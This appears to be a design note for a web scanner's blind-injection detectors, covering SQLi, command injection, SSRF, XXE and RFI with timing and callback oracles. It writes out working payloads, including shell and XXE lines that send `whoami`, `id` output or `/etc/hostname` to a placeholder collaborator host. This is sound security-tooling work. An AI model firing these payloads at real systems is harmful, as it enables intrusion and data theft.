# v8.0 Research — Blind / Out-of-Band Injection Families & Black-Box Oracles

Research dimension: **FAMILIES** (payload techniques + confirmation oracles). Grounds v8 REQUIREMENTS/ROADMAP.
Ground truth read in-tree: `src/detect/{sqli,cmdi,ssti}.rs`, `src/detect/inject/{mod,differential}.rs`,
`src/detect/harness.rs`, `src/capability.rs`. **Report-only** — no source/build/test/commit.

> Scope reminder (locked): time-based blind SQLi + cmdi; OOB-callback blind SQLi + cmdi; SSRF; OOB XXE; RFI.
> Read-safe / non-destructive payloads only. Black-box only. All probes ride `Harness::inject*` (one chokepoint).
> Cloud-metadata SSRF (`169.254.169.254`) is OUT OF SCOPE / deferred.

---

## 0. Two confirmation models (the spine of v8)

Every v8 family is one of exactly two oracle shapes. This distinction drives the harness/collaborator design.

### 0.1 Synchronous timing oracle (in-loop) — time-based families
The delay materializes **inside the same HTTP response** the probe elicited. The oracle measures wall-clock
elapsed time around `harness.inject(...)` and compares delayed-vs-baseline **within `run()`**, exactly like the
v7 `SstiDetector`/`CmdiDetector` compare response bodies. No external infrastructure, no async wait, no
collaborator. Testable net-free by injecting a fake `Harness`/clock. Applies to: **time-based blind SQLi**,
**time-based blind cmdi**, and (semi-blind) **SSRF port-timing** as a fallback.

### 0.2 Deferred (asynchronous) OOB-callback oracle — collaborator families
The probe carries a **unique per-probe token** (`<nonce>.<session>.<collab-domain>`). The target, if
vulnerable, makes an **out-of-band DNS/HTTP hit to the collaborator LATER**, decoupled from the HTTP response.
Confirmation = the oracle **correlates a collaborator interaction back to the probe's token**, which arrives on a
separate polling channel after `harness.inject(...)` has already returned. Applies to: **OOB-callback blind
SQLi**, **OOB-callback blind cmdi**, **SSRF (blind)**, **OOB XXE**, **RFI**.

Design implication (§ locked "deferred-confirmation model"):
- `harness.inject(probe_with_token)` runs through the normal gate chain and returns (usually a boring 200/500);
  the finding is NOT decided there.
- A separate **collaborator client** (poll-only, outbound) is queried at/after a drain point; each returned
  interaction's subdomain yields the token → look up which `(candidate, family, payload)` minted it → emit Firm.
- This means v8 needs a **two-phase detect flow**: (1) *plant* probes (inject, remember token→probe map), then
  (2) *harvest* (poll collaborator, correlate, emit). Contrast v7 where inject-and-decide is one synchronous
  step. A `NotObserved` at harvest time ≠ `NotPresent` — the callback may simply not have arrived / be blocked.

### 0.3 Collaborator model (default = external client, opt-in built-in listener)
Grounding: interactsh (ProjectDiscovery) and Burp Collaborator are the canonical OAST engines.
- **Correlation by unique subdomain.** interactsh embeds a correlation ID = `<preamble>` (per-session, default
  20 chars) + per-payload `nonce` (default 13 chars, 36¹³ space → collision-free at scan speed) as the leftmost
  labels of the callback domain, e.g. `whoami.<cid>.oast.example`. The server extracts the CID from the incoming
  interaction's subdomain (DNS query name / HTTP Host / SMTP envelope) with no DB lookup.
  [interactsh docs](https://docs.projectdiscovery.io/tools/interactsh/overview),
  [interactsh repo](https://github.com/projectdiscovery/interactsh).
- **Poll, don't listen.** `interactsh-client` registers (uploads an RSA public key), then GET-polls the server
  every N s (default 5 s); the server AES-encrypts each interaction and RSA-wraps the AES key so only the client
  decrypts (zero-knowledge). Timeout default 60 s. → **The default EvoCrawl binary needs only a URL + token to
  poll; NO inbound port.** [interactsh docs](https://docs.projectdiscovery.io/tools/interactsh/overview).
- **Burp Collaborator** is the same idea: generate `<id>.oastify.com`, inject, then poll for DNS/HTTP callbacks
  correlated by the id. [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator).
- **Opt-in built-in listener** (feature-gated, OFF default): a minimal DNS+HTTP catcher binding local ports,
  used when the operator has no external OAST. Must be origin/scope-disciplined (see §9).

**Net-free test seam (locked):** define an injectable `CollaboratorClient` trait —
`register() -> session`, `new_probe_token() -> String`, `poll() -> Vec<Interaction{token, proto, ...}>`. Real impl
= interactsh/Burp/HTTP-poll or built-in listener; test impl = an in-memory fake that returns scripted
interactions. `cargo test` never touches the network; each family test drives the fake to prove
correlate→emit and (negative control) no-interaction→no-emit.

---

## 1. Time-based blind SQLi  (SQLI-time, CWE-89) — SYNCHRONOUS

### Read-safe payload set (per-DBMS sleep primitives; SELECT-only, no writes/stacked mutations)
All are pure delay injected into a **read** query — no INSERT/UPDATE/DELETE, no `xp_cmdshell`, no `INTO OUTFILE`.
Inject both a **quoted-context** and **unquoted/numeric-context** variant; conditional wrappers make the delay
provably attacker-controlled.

| DBMS | Delay primitive (read-safe) | Conditional (controllable) form |
|---|---|---|
| MySQL/MariaDB | `SLEEP(N)` ; heavy `BENCHMARK(2000000,MD5(NOW()))` | `... AND IF(1=1,SLEEP(N),0)` / `' AND SLEEP(N)-- -` |
| PostgreSQL | `pg_sleep(N)` | `... AND (SELECT 1 FROM pg_sleep(N))` / `'||(SELECT pg_sleep(N))||'` |
| MSSQL | `WAITFOR DELAY '0:0:N'` | `'; IF(1=1) WAITFOR DELAY '0:0:N'-- -` (a bare `WAITFOR` is not a mutation) |
| Oracle | heavy query `dbms_pipe.receive_message(('a'),N)` ; `(SELECT count(*) FROM all_users t1,all_users t2,all_users t3)` | `... AND N=(SELECT ... dbms_pipe.receive_message ...)` |
| SQLite | **none** (no sleep primitive) | report `Unavailable`/`Degraded` for SQLite, never a false "clean" |

Sources: [PayloadsAllTheThings SQLi — Time Based](https://swisskyrepo.github.io/PayloadsAllTheThings/SQL%20Injection/)
(`' AND SLEEP(5)`, `'; WAITFOR DELAY '00:00:05' --`, `BENCHMARK(...)`);
[PortSwigger — Blind SQLi with time delays](https://portswigger.net/web-security/sql-injection/blind);
[sqlmap injection detection](https://deepwiki.com/sqlmapproject/sqlmap/3.2-injection-detection);
[sqlmap Techniques wiki](https://github.com/sqlmapproject/sqlmap/wiki/Techniques);
Oracle `dbms_pipe.receive_message` heavy-delay: [HackTricks SQLi](https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html).

### Target behavior
A vulnerable endpoint concatenates the param into a SQL string; the delay function executes server-side, so the
**HTTP response is held back ~N seconds** iff the injected SQL ran. SQLite (no sleep) simply can't reveal this
timing channel — hence honest `Unavailable`, not a negative.

### Black-box confirmation oracle (calibration to beat jitter)
Mirror the v7 discipline (seeded RNG, differential, stability gate) but on the **time axis** instead of the body:
1. **Baseline calibration:** issue the same benign request K times (e.g. K=3–5), record RTTs; compute baseline
   median `μ` and spread (max or IQR) `σ`. This is the timing analogue of `differential::is_stable` — a wildly
   variable baseline (`σ` large) means the endpoint is too noisy to time-test → **no finding** (C2-equivalent).
2. **Choose N ≫ jitter:** delay N (e.g. 5–10 s) chosen so N is far above `μ+σ` and network variance. sqlmap's
   own default detection delay is 5 s.
3. **Delayed probe:** inject `SLEEP(N)`-form; require `RTT_delayed ≥ μ + N·f` (f≈0.6–0.9 margin) i.e. the extra
   time tracks N, not a random spike.
4. **Dose-response confirmation (the FP-killer):** re-probe with a **different N'** (e.g. N=2 then N=7) using
   **seeded** selection; require the measured extra delay to **scale with the requested N** (`Δ(N') − Δ(N) ≈ N'−N`).
   A slow-but-constant endpoint (heavy page, rate-limit) fails dose-response → no finding. This is the timing
   equivalent of SSTI's "product only a real engine could compute."
5. **Negative sub-probe:** inject the **false-conditional** form `AND IF(1=2,SLEEP(N),0)` — must NOT delay. A
   true/false pair that both delay (or neither) = not controllable → no finding.

### FP guards
- Reject on unstable baseline (jitter gate) before any timing claim.
- Require **monotonic dose-response** across ≥2 distinct N values (defeats coincidental slowness, GC pauses,
  cold caches, WAF tarpits).
- Require **true-delays / false-doesn't** conditional pair (defeats a globally slow endpoint).
- Cap N and trials against the harness budget/rate gates — timing tests are expensive; draw from a reserved
  `EnumBudget` partition (§8) so they can't starve XSS/IDOR.
- Retry-once tolerance for a single outlier RTT (median-of-k, not mean) to avoid a lone hiccup firing/suppressing.

### Negative-control idea
A deterministic net-free "slow but safe" fake `Harness`: returns a **fixed** large latency (e.g. always 6 s)
regardless of payload/N. The oracle MUST NOT fire (fails dose-response + false-conditional). A second fake that
scales latency with N (and only for the true-conditional) MUST fire. Both seeded, no real network.

### Sync-vs-async & destructive deferrals
- **Synchronous** (§0.1): decided in-loop from measured RTT; no collaborator.
- Destructive/deferred: stacked-query time delays that require statement stacking on a mutating verb, and any
  `WAITFOR`/heavy-query behind a POST/PUT without `allow_destructive` — **DEFERRED** (blocked by method gate).

---

## 2. Time-based blind cmdi  (CMDI-time, CWE-78) — SYNCHRONOUS

### Read-safe payload set (delay primitives across shells; non-destructive)
Separators (already in v7 `cmdi.rs::CMDI_SEPARATORS`): `; `, `| `, `&& `, `|| `, `\n`, plus Windows `& ` and
command-substitution `` `…` `` / `$(…)`.

| Platform | Read-safe delay primitive |
|---|---|
| Linux/Unix | `sleep N` ; `ping -c N 127.0.0.1` (each echo ≈1 s) |
| Windows | `ping -n N 127.0.0.1` ; `timeout /t N` |
| cross-plat substitution | `$(sleep N)` , `` `sleep N` `` , `\|\|ping -c N 127.0.0.1\|\|` |

`ping 127.0.0.1` and `sleep` read nothing and change nothing → read-safe. Sources:
[PayloadsAllTheThings Command Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/);
[PortSwigger — Blind OS command injection with time delays](https://portswigger.net/web-security/os-command-injection)
(`& ping -c 10 127.0.0.1 &`, `|| ping -c 10 127.0.0.1 ||`);
[PayloadPlayground cmdi cheatsheet](https://payloadplayground.com/cheatsheets/command-injection).

### Target behavior
The shell executes the injected `sleep`/`ping`, holding the HTTP response ~N seconds. Blind because no command
output is reflected (the common case v7 explicitly deferred: see `cmdi.rs` `[RT:m1]` note → `Degraded`).

### Black-box confirmation oracle
**Identical timing machinery to §1** (calibrate baseline → jitter gate → N≫jitter → **dose-response across ≥2
N** → false-form must-not-delay). The only difference is the payload alphabet (shell sleep vs SQL sleep). Reuse
the same timing helper the SQLi-time oracle uses — one calibrated-timing primitive, two payload sets (mirrors how
v7 SQLi-boolean and NoSQLi both compose `differential::three_way_differential`).
- `ping -c N` gives a natural dose-response (N echoes ≈ N seconds) that strengthens confirmation.

### FP guards
Same as §1: unstable-baseline reject, monotonic dose-response, budget/rate discipline, median-of-k. Extra:
because separators vary, dedup per `(endpoint,param)` (v7 `seen` triple) so one delay isn't recounted across
separators.

### Negative-control idea
Same fixed-latency fake `Harness` as §1 → must NOT fire; scaling fake → must fire. Also: an endpoint that
reflects the literal `sleep N` string in the body but never delays (echo, not exec) must NOT fire — proves the
oracle keys on *time*, not on substring (analogous to v7 cmdi's echo negative control).

### Sync-vs-async & destructive deferrals
- **Synchronous** (§0.1).
- Any delay primitive chained with a destructive command (`rm`, `>`, `curl -O`, service kill) is **DEFERRED** /
  never synthesized; only `sleep`/`ping`/`timeout` are read-safe. POST/PUT loci without `allow_destructive` →
  method gate denies (neutral).

---

## 3. OOB-callback blind SQLi  (SQLI-oob, CWE-89) — DEFERRED

### Read-safe vs destructive payload set (per-DBMS; token = collaborator subdomain)
| DBMS | OOB primitive → callback | Read-safe? |
|---|---|---|
| **MSSQL** | `EXEC master..xp_dirtree '\\<token>.<collab>\a'` (UNC → DNS/SMB resolve) | **Read-safe for detection** (dir-list of a remote share; no local write). Fires a DNS hit. Limited to TCP/445 & some 2019 builds. |
| **Oracle** | `UTL_INADDR.get_host_address('<token>.<collab>')` (DNS) ; `UTL_HTTP.request('http://<token>.<collab>/')` (HTTP) ; `DBMS_LDAP.INIT('<token>.<collab>',80)` | **Read-safe** (name resolution / GET). Note 11g+ ACLs may block. |
| **MySQL (Windows only)** | `LOAD_FILE('\\\\<token>.<collab>\\a')` (UNC → DNS) | Read-safe *read* of a UNC path (Windows + `secure_file_priv` off). |
| **MySQL** | `SELECT ... INTO OUTFILE '\\\\<token>.<collab>\\a'` | **DESTRUCTIVE (writes a file)** → **DEFERRED** (requires `allow_destructive`; blocked by gate). |
| **PostgreSQL** | (no clean built-in DNS/HTTP; needs extensions/`COPY ... PROGRAM`) | `COPY ... PROGRAM` = RCE/destructive → **DEFERRED**. Postgres OOB reports `Unavailable`. |
| **SQLite** | none | `Unavailable`. |

Sources: [PayloadsAllTheThings SQLi — Out of Band (OAST)](https://swisskyrepo.github.io/PayloadsAllTheThings/SQL%20Injection/)
(`LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')`, `xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'`,
`UTL_INADDR.get_host_address(...)`);
[MSSQL Injection cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MSSQL%20Injection.md);
[OracleSQL Injection cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md);
NetSPI `xp_dirtree` UNC → [NetSPI](https://www.netspi.com/blog/technical-blog/network-penetration-testing/hijacking-sql-server-credentials-agent-jobs/);
[PortSwigger — OAST SQLi](https://portswigger.net/web-security/sql-injection/blind).

### Target behavior
The injected SQL forces the **DB server** to resolve/fetch the collaborator subdomain → a DNS query (and maybe
HTTP/SMB) hits the collaborator carrying the unique token. Works when timing/boolean channels are dead or when
DNS egress exists but HTTP doesn't.

### Black-box confirmation oracle (deferred correlation)
1. **Plant:** mint `token = new_probe_token()`; build the per-DBMS payload embedding `<token>.<collab>`; inject
   through `harness.inject` (record `token → (candidate, "sqli-oob", payload)`). Response is ignored for the verdict.
2. **Harvest:** poll `CollaboratorClient`; for each interaction, extract the token from the subdomain and match
   the plant map. A DNS **or** HTTP interaction carrying the exact token ⇒ **Firm** SQLi-oob finding (the DB
   reached the token only if the injected SQL executed).
3. Try DBMS payloads in a fixed (seeded) order; first correlated token wins and fingerprints the DBMS.

### FP guards
- **Token uniqueness** = the guard: 36¹³ nonce space (interactsh) makes an accidental collision essentially
  impossible; a callback carrying THIS probe's token could only come from THIS injection.
- Only count interactions whose token is in the plant map (ignore unrelated/background collab traffic).
- **Scanner-origin exclusion:** the collaborator hit must originate from the *target*, not from EvoCrawl's own
  resolver. Never let the scanner itself resolve the token (§9) — otherwise the scanner becomes the callback
  source and self-confirms. Guard by not DNS-resolving payload domains locally and (if the built-in listener is
  used) recording source IP ≠ scanner.
- If no collaborator configured → report `Unavailable`/`PolicyBlocked`, **never** "clean" (§9.3 honesty).

### Negative-control idea
Fake `CollaboratorClient` that returns **zero** interactions after planting → oracle MUST NOT fire (proves
absence-of-callback → NotObserved, not a fabricated finding). Second fake returns an interaction with the exact
planted token → MUST fire. Third fake returns an interaction with a *different* token → MUST NOT fire (proves
correlation, not "any callback ⇒ finding").

### Sync-vs-async & destructive deferrals
- **Asynchronous** (§0.2): plant then harvest.
- Deferred/destructive: MySQL `INTO OUTFILE`, Postgres `COPY PROGRAM`, MSSQL `xp_cmdshell`-based exfil, and any
  stacked-mutation OOB → **DEFERRED** (need `allow_destructive`; blocked by method/destructive gates).

---

## 4. OOB-callback blind cmdi  (CMDI-oob, CWE-78) — DEFERRED

### Read-safe payload set (DNS/HTTP callback via injected command; no data write)
Cross-platform, detection-only (resolve/GET the token; do not exfiltrate files for the *detection* probe):
- **DNS (preferred, cross-platform):** `; nslookup <token>.<collab>` , `& nslookup <token>.<collab>` ,
  `\|\| nslookup <token>.<collab> \|\|` , `` `nslookup <token>.<collab>` ``, `$(nslookup <token>.<collab>)`.
  `nslookup` has near-identical Linux/Windows syntax → ideal probe.
- **HTTP:** `; curl http://<token>.<collab>/` , `; wget -q -O- http://<token>.<collab>/` (Linux) ; Windows
  `curl`/`Invoke-WebRequest http://<token>.<collab>/`.

Sources: [PayloadsAllTheThings Command Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/);
[PortSwigger — Blind OS command injection with OOB interaction](https://portswigger.net/web-security/os-command-injection)
(`& nslookup <burp-collaborator> &`); nslookup cross-platform note
[Tevora](https://www.tevora.com/threat-blog/one-payload-to-rule-them-all-cross-platform-blind-os-command-injection/).

### Target behavior
The shell runs `nslookup`/`curl`, causing the **server host** to resolve/fetch the token → collaborator DNS/HTTP
hit. Detection needs only the *lookup*, not data exfil — so the detection probe stays read-safe (no
`$(whoami)` exfil for the plain confirm; that's an escalation).

### Black-box confirmation oracle
**Same deferred plant→harvest→correlate as §3.** Distinguish family by which token map matched
(`"cmdi-oob"`). A correlated DNS/HTTP callback carrying the token ⇒ **Firm** cmdi-oob (only a shell that executed
`nslookup`/`curl` could reach the token). Reuse the same `CollaboratorClient` trait and correlation helper as §3
— OOB confirmation is one mechanism, several payload families feed it (mirrors v7's shared substrate).

### FP guards
Same token-uniqueness + plant-map-only + scanner-origin-exclusion guards as §3. Additional: dedup per
`(endpoint,param)`; try separators in seeded order but count at most one callback per candidate.

### Negative-control idea
Same three fake-collaborator scenarios as §3 (no-callback / matching-token / wrong-token). Plus: an endpoint that
echoes the literal `nslookup <token>...` string in the body but makes no callback must NOT fire — the oracle keys
on the *collaborator interaction*, not response substring.

### Sync-vs-async & destructive deferrals
- **Asynchronous** (§0.2).
- Data-exfil variants (`nslookup $(whoami).<token>...`, `curl ...?d=$(id|base64)`) read local data → treat as
  **escalation, deferred** beyond the read-safe confirm; anything with `rm`/redirection/writes is destructive →
  DEFERRED (method/destructive gate).

---

## 5. SSRF  (SSRF-01, CWE-918) — DEFERRED (blind) / SEMI-BLIND (reflection or timing)

### Read-safe payload set
Payload = the collaborator URL itself. Read-safe (a GET/resolve of an attacker URL; no state change).
- Full-URL params: `url=http://<token>.<collab>/` (and `https://`). Also inject into: `dest`, `redirect`, `uri`,
  `path`, `continue`, `next`, `data`, `reference`, `site`, `feed`, `host`, `to`, `out`, `callback`, `return`,
  `page`, `image`, `img`, `domain`, `webhook`, `link`, `src`, `source`, `target`, `preview`, `proxy`, `fetch`,
  `pdf`, `template` — the canonical SSRF-prone names.
- Contexts beyond query params: JSON body fields (`"url"`, `"webhook"`, `"callback"`), `Referer`/`X-Forwarded-*`
  headers, and file/URL-fetch fields (image/pdf/xml renderers, webhook registration).

Sources: [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf);
[PayloadsAllTheThings SSRF](https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Request%20Forgery/);
[Detectify SSRF params list](https://blog.detectify.com/best-practices/server-side-request-forgery-ssrf/).

### Target behavior
The server fetches the supplied URL → collaborator gets a DNS resolve (+ HTTP request with the token in the
`Host`/path). **Blind** when the response body isn't returned; **semi-blind** when part of the fetched response
is reflected back to the client.

### Black-box confirmation oracle (three tiers, most→least reliable)
1. **OOB callback (primary, deferred):** plant `http://<token>.<collab>/` in a candidate URL param; harvest;
   an HTTP interaction carrying the token ⇒ **Firm** SSRF (server-side fetch happened). A DNS-only hit ⇒
   **Tentative** (resolution ≠ full fetch; PortSwigger/programs often want the HTTP request) — record as a
   lower-confidence signal, not Firm.
2. **Semi-blind reflection (synchronous):** point the param at a **benign, in-scope, scanner-controlled marker
   endpoint** (or the collaborator's HTTP page that returns a unique marker) and check the target's response body
   for that marker → the server fetched and reflected it. Uses the v7 body-inspection pattern; no external wait.
3. **Port-timing fallback (synchronous, weak):** open vs filtered internal port yields fast vs timeout — only a
   `Tentative` hint, never Firm (jitter-prone; see §1 calibration caveats).

### FP guards
- Token uniqueness + plant-map correlation (as §3/§4).
- **Firm requires the HTTP interaction** (full server-side fetch), not merely a DNS resolve — a DNS-only pingback
  can be a resolver artifact; downgrade to Tentative (PortSwigger/bug-bounty consensus).
- **Scanner-must-not-be-the-fetcher:** never follow/emit for a fetch that originated from EvoCrawl's own client;
  the callback source must be the target. This is also the "scanner ≠ SSRF vector" safety rule (§9).
- Redirect/`gopher://`/alt-IP-encoding bypasses and internal-service pivoting → out of scope for detection
  (deferred); detection stops at "server fetched my token."

### Negative-control idea
Fake collaborator returns no interaction for a target that never fetches → MUST NOT fire. Matching-token HTTP
interaction → Firm; DNS-only-token interaction → Tentative (asserts the tiering). A reflection fake whose body
lacks the marker → MUST NOT fire on tier 2.

### Sync-vs-async & scope deferrals
- **Async** (tier 1) + **synchronous** (tiers 2–3).
- **OUT OF SCOPE / DEFERRED:** cloud-metadata (`169.254.169.254`, `metadata.google.internal`), internal
  port-scan enumeration, `gopher://`-to-RCE, DNS-rebinding — detection targets only the collaborator round-trip.

---

## 6. OOB XXE  (XXE-01, CWE-611) — DEFERRED

### Read-safe payload set (external general entity + OOB parameter-entity DTD)
Only fire the probe where XML is actually accepted: `Content-Type: application/xml`/`text/xml`, SOAP envelopes,
SVG uploads, and OOXML (`.docx`/`.xlsx`/`.pptx` → `word/document.xml`). Read-safe: the *detection* probe causes a
network callback, not local-file exfil.

- **Minimal external-DTD fetch (detection-only, preferred):** make the parser fetch the collaborator — no file
  read in the confirm probe:
  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE r [ <!ENTITY % xxe SYSTEM "http://<token>.<collab>/x.dtd"> %xxe; ]>
  <r>x</r>
  ```
  A DNS/HTTP hit on `<token>.<collab>` confirms the parser resolved external entities — no `/etc/passwd` needed.
- **External general entity (semi-blind, if reflected):**
  `<!DOCTYPE t [<!ENTITY xxe SYSTEM "http://<token>.<collab>/">]> ... &xxe; ...`
- **OOB parameter-entity DTD exfil (escalation, hosts `evil.dtd` on collaborator):**
  ```xml
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % eval "<!ENTITY &#x25; ex SYSTEM 'http://<token>.<collab>/?d=%file;'>">
  %eval; %ex;
  ```
- **SVG:** same DOCTYPE inside an `<svg>` upload; **SOAP:** DOCTYPE before `<soap:Envelope>`; **DOCX:** patch
  `word/document.xml` and re-zip.

Sources: [PortSwigger — Blind XXE / OOB](https://portswigger.net/web-security/xxe/blind);
[PayloadsAllTheThings XXE Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/XXE%20Injection/)
(OOB DTD exfil, XXE-in-SVG, XXE-in-SOAP, XXE-in-DOCX).

### Target behavior
A misconfigured XML parser resolves the external (parameter) entity → fetches the collaborator URL → token hit.
Blind XXE returns nothing in-band; the callback is the only signal.

### Black-box confirmation oracle
**Deferred plant→harvest→correlate (as §3):** plant the external-DTD-fetch payload with `<token>.<collab>` in an
XML-accepting locus; harvest; a token-carrying DNS/HTTP interaction ⇒ **Firm** XXE-oob (only entity resolution
reaches the token). Semi-blind: if `&xxe;` content is reflected in-band, that's a synchronous Firm too (body
inspection, v7 pattern). Marker rule: the fetched-content-reflection variant must show the collaborator's unique
marker, not the literal payload.

### FP guards
- Token uniqueness + plant-map-only correlation + scanner-origin exclusion (as §3).
- Only probe genuinely XML-accepting loci (Content-Type / SOAPAction / accepted upload types); otherwise report
  `NotObserved` for that endpoint — don't spray XML at non-XML params.
- Detection uses the **fetch-only** DTD (no `file://` read) so the confirm probe is read-safe; a plain external
  fetch callback is sufficient for Firm.

### Negative-control idea
Fake collaborator: no interaction → MUST NOT fire; matching token → Firm; wrong token → no fire. Plus: a target
that echoes the XML payload verbatim but makes no callback (parser rejected/ignored the DTD) → MUST NOT fire.

### Sync-vs-async & destructive deferrals
- **Async** (fetch-callback) + **sync** (reflected general entity).
- File-exfil parameter-entity payloads read local files → **escalation/deferred** past the read-safe confirm;
  error-based exfil and `expect://`/`php://`-style RCE → DEFERRED. XML sent on POST/PUT without
  `allow_destructive` → method gate (SOAP/XML is usually POST; treat like GraphQL-query read classification only
  if provably side-effect-free, else gated).

---

## 7. RFI  (RFI-01, CWE-98) — DEFERRED

### Read-safe payload set (remote include of a collaborator URL)
Inject a **remote URL** into include/template/page params: `page`, `file`, `include`, `template`, `path`, `lang`,
`view`, `module`, `theme`, `doc`, `layout`, `content`.
- `?page=http://<token>.<collab>/x` , `?file=http://<token>.<collab>/x.txt` , `?template=http://<token>.<collab>/x`
- (bypass variants exist — null byte `%00`, double-encoding — but keep the base probe simple + read-safe).

Sources: [PayloadsAllTheThings File Inclusion (RFI/LFI)](https://swisskyrepo.github.io/PayloadsAllTheThings/File%20Inclusion/);
[OWASP — Testing for Remote File Inclusion](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion);
[Invicti RFI](https://www.invicti.com/learn/remote-file-inclusion-rfi/).

### Target behavior
A vulnerable `include($_GET[...])`-style sink (PHP `allow_url_include=On`, or equivalent template loader)
**fetches the remote URL** to include/render it → the collaborator sees a DNS/HTTP hit for the token.
`allow_url_include` deprecated since PHP 7.4, so RFI is rarer now → honest coverage matters (often
`NotObserved`).

### Black-box confirmation oracle
**Deferred plant→harvest→correlate (as §3):** plant `http://<token>.<collab>/…` in an include-like param;
harvest; a token-carrying HTTP interaction ⇒ **Firm** RFI (the app fetched the remote include). Semi-blind: host
a benign marker (e.g. plain text `EVO-RFI-<nonce>`) at the collaborator HTTP page and, if the target reflects the
included content, match the marker in-band → synchronous Firm.

### FP guards
- Token uniqueness + plant-map correlation + scanner-origin exclusion (as §3).
- Prefer the **HTTP** interaction (actual fetch) for Firm; DNS-only ⇒ Tentative.
- **Read-safe framing:** the hosted include is a benign inert marker (plain text / harmless template), never a
  webshell/`system("id")` payload — detection needs only the fetch, not execution. Executing-payload RFI (webshell
  drop, RCE) is **DEFERRED / destructive**.

### Negative-control idea
Fake collaborator no-interaction → no fire; matching-token HTTP → Firm; wrong token → no fire. Contrast with LFI
(v7 `path_traversal.rs`): an endpoint vulnerable to **local** inclusion (reads a local file, no outbound fetch)
must NOT fire the RFI oracle — RFI's signal is the *remote fetch callback*, which LFI never produces. This is the
crisp RFI-vs-LFI discriminator.

### Sync-vs-async & destructive deferrals
- **Async** (fetch-callback) + **sync** (reflected-marker semi-blind).
- Webshell/code-exec includes, `data://`/`php://filter` RCE, write-based inclusion → **DEFERRED**.

---

## 8. Integration with the v7 substrate (grounded in-tree)

- **One send chokepoint (locked).** All *probe* sends ride `Harness::inject`/`inject_as`/`inject_json`
  (`src/detect/harness.rs`). Time-based oracles simply wrap the existing `inject` call with a monotonic clock
  (measure `Instant` around the awaited send) — `HarnessResult` currently carries `status/body/request/headers/
  final_url` but **no timing field**, so v8 either (a) times in the oracle around `inject`, or (b) adds an
  `elapsed: Duration` to `HarnessResult` (small, additive, `inject`-gated). Prefer (a) to keep the struct byte
  stable for the default graph; (b) is cleaner if reused widely. **The collaborator poll is NOT a probe-carrying
  request to the target** → it may use a separate poll client without violating the chokepoint (it never touches
  the target; it queries the OAST server). This must be documented as an intentional, non-target egress path.
- **Detector trait & registry.** Each family is a `Detector` (`src/detect/mod.rs`) with `name/candidates/run/
  family_coverage`, registered like v7 oracles, replacing the matching `reserved` stub
  (`src/detect/inject/reserved.rs`). The seven reserved slots already exist; family phases swap in real oracles.
- **Deferred flow needs a harvest hook.** v7's `run()` returns findings synchronously. OOB families must (1)
  plant in `run()` (inject + remember token→probe), then (2) be drained by a post-pass that polls the
  `CollaboratorClient` once at end-of-scan (or on a timer) and emits correlated findings. Roadmap must add this
  harvest phase to the detect loop (a new trait method e.g. `harvest(&self, collab) -> Vec<Finding>`, or a
  scan-level drain). Time-based families need no harvest (synchronous).
- **Budget/rate discipline.** Timing and OOB probes are expensive/slow. Draw from a **reserved `EnumBudget`
  partition** (`harness.rs::EnumBudget`, the BOLA precedent) so blind probing can't starve the shared
  XSS/IDOR/inband detect budget. Gate order (scope→method→destructive→budget→rate) is extended, never bypassed.
- **Seeded determinism.** Reuse the v7 `DEFAULT_SEED` + `rand_chacha` pattern for: N/N' selection (timing),
  separator ordering, and any nonce fallback when the collaborator is the injectable fake. `PROBE_COUNTER` gives
  grep-unique markers per probe (as in `cmdi.rs`/`ssti.rs`).
- **Differential reuse.** The timing oracle is the *time-axis analogue* of `differential::is_stable` /
  `three_way_differential` — a jitter/stability gate + a true/false (dose-response) contrast. Consider a
  `timing.rs` sibling helper in `src/detect/inject/` composed by both time-based families (as `differential.rs`
  is composed by SQLi-boolean and NoSQLi).

## 9. §9.3 honest-coverage mapping & scanner-safety (locked)

Per-family `family_coverage()` → `CapabilityStatus` (`src/capability.rs`), never a silent omission:

| Situation | Status | Note example |
|---|---|---|
| Oracle probed, callback/delay confirmed | (finding emitted) `Supported`/`Degraded` | family confirmed on ≥1 locus |
| Probed, no delay/callback observed | `NotObserved` | "probed; no timing/OOB signal — ≠ NotPresent" |
| OOB family, **no collaborator configured** | `Unavailable` / `PolicyBlocked` | "OOB unavailable: no collaborator; NOT a clean result" |
| Time-based on SQLite / OOB on Postgres/SQLite | `Unavailable` | "no delay/OOB primitive for this DBMS" |
| Destructive variant needed, no `allow_destructive` | `PolicyBlocked` | "confirm requires write primitive → blocked" |
| Feature-gated off in this build | `Unavailable` | family compiled out |

**`NotObserved` ≠ `NotPresent`** (hard, `capability.rs` doc). When no collaborator is set, OOB families MUST
report `Unavailable`/`PolicyBlocked`, **never** a false-negative "clean."

**Scanner must not become an SSRF/exfil vector (locked).**
- The collaborator client is **poll-only outbound** to a configured OAST URL+token; the built-in listener
  (opt-in) binds local ports and must record source and stay origin/scope-disciplined.
- **Never resolve/fetch payload collaborator domains from the scanner itself** — otherwise EvoCrawl becomes the
  callback source and self-confirms every probe. Correlation must attribute the interaction to the *target*
  (source ≠ scanner for the built-in listener; for external OAST, the scanner never emits the token except inside
  a gated probe body).
- Probe URLs point only at the collaborator token domain; the scanner does not follow server-returned redirects
  into internal ranges for these families (SSRF internal pivoting is out of scope/deferred).

## 10. External source index (every technique cited)
- PayloadsAllTheThings — SQLi (time-based, OAST): https://swisskyrepo.github.io/PayloadsAllTheThings/SQL%20Injection/
- PayloadsAllTheThings — MSSQL / Oracle Injection cheatsheets:
  https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MSSQL%20Injection.md ,
  https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md
- PayloadsAllTheThings — Command Injection: https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/
